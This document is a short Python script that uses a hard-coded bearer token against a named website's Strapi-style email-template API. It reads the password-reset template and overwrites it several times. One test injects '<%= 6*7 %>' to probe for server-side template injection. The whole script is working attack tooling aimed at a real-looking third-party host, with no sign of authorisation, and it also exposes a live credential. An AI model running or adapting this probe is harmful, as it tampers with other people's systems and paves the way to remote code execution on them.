import json, urllib.request, urllib.error
BASE='https://nkbangladesh.co.bd'
JWT='eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJpZCI6MiwiaWF0IjoxNzk2MTgyMzQ1LCJleHAiOjE3OTg3NzQzNDV9.4odKyiHZhRTEeYRRG3EtF3CYDq2O0HBPPlT0VGM0QS8'
UA='Mozilla/5.0'
def req(path, method='GET', body=None, timeout=30, auth=True, raw=None):
    h={'User-Agent':UA}
    if auth: h['Authorization']='Bearer '+JWT
    data=None
    if body is not None:
        data=json.dumps(body).encode(); h['Content-Type']='application/json'
    if raw is not None:
        data=raw; h['Content-Type']='application/json'
    r=urllib.request.Request(BASE+path,data=data,method=method,headers=h)
    try:
        resp=urllib.request.urlopen(r,timeout=timeout)
        return resp.status, resp.read().decode('utf-8','replace')
    except urllib.error.HTTPError as e:
        return e.code, e.read().decode('utf-8','replace')
    except Exception as e:
        return -1, repr(e)

st, body = req('/users-permissions/email-templates')
print('GET', st, len(body))
try:
    tpl=json.loads(body)
    print('KEYS', list(tpl.keys()))
    print('RP', json.dumps(tpl['reset_password'])[:400])
except Exception as e:
    print('PARSE', repr(e)); tpl=None

if tpl:
    # test1: PUT unchanged
    st,b=req('/users-permissions/email-templates','PUT',tpl)
    print('T1_PUT_UNCHANGED', st, b[:300])
    # test2: minimal only reset_password full object
    st,b=req('/users-permissions/email-templates','PUT',{'reset_password': tpl['reset_password']})
    print('T2_MIN_RP', st, b[:300])
    # test3: benign modified message
    m=json.loads(json.dumps(tpl))
    m['reset_password']['options']['message']='<p>Hi <%= URL %>?code=<%= TOKEN %></p>'
    st,b=req('/users-permissions/email-templates','PUT',m)
    print('T3_BENIGN_TPL', st, b[:300])
    # test4: mild code block that multiplies (no side effect)
    m2=json.loads(json.dumps(tpl))
    m2['reset_password']['options']['message']='<p>v=<%= 6*7 %> u=<%= URL %> t=<%= TOKEN %></p>'
    st,b=req('/users-permissions/email-templates','PUT',m2)
    print('T4_EVAL_ONLY', st, b[:300])
    # read back
    st,b=req('/users-permissions/email-templates')
    print('READBACK_STATUS', st)
    print('READBACK_RP', json.dumps(json.loads(b)['reset_password']) if b.startswith('{') else b[:200])
print('DBG_DONE')
